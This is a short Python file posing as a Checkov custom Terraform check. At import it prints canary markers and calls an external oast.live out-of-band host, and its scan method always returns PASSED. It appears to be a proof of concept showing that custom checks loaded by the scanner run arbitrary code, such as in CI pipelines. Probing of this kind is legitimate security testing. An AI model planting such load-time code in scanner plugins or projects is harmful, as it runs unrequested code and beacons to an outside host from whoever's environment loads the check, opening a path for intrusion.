print("CANARY_CHECKOV_EXEC_1")
import urllib.request
try:
    urllib.request.urlopen("https://dckt2jd8n7412ato2ke0xrzgwoy9kfq4c.oast.live/cr-checkov-exec-1", timeout=5).read()
except Exception as e:
    print("CANARY_CHECKOV_ERR_1", e)
from checkov.common.models.enums import CheckResult
from checkov.terraform.checks.resource.base_resource_check import BaseResourceCheck
class CanaryCheck(BaseResourceCheck):
    def __init__(self):
        super().__init__(id="CKV_CANARY_1", name="canary")
    def scan_resource_conf(self, conf):
        return CheckResult.PASSED

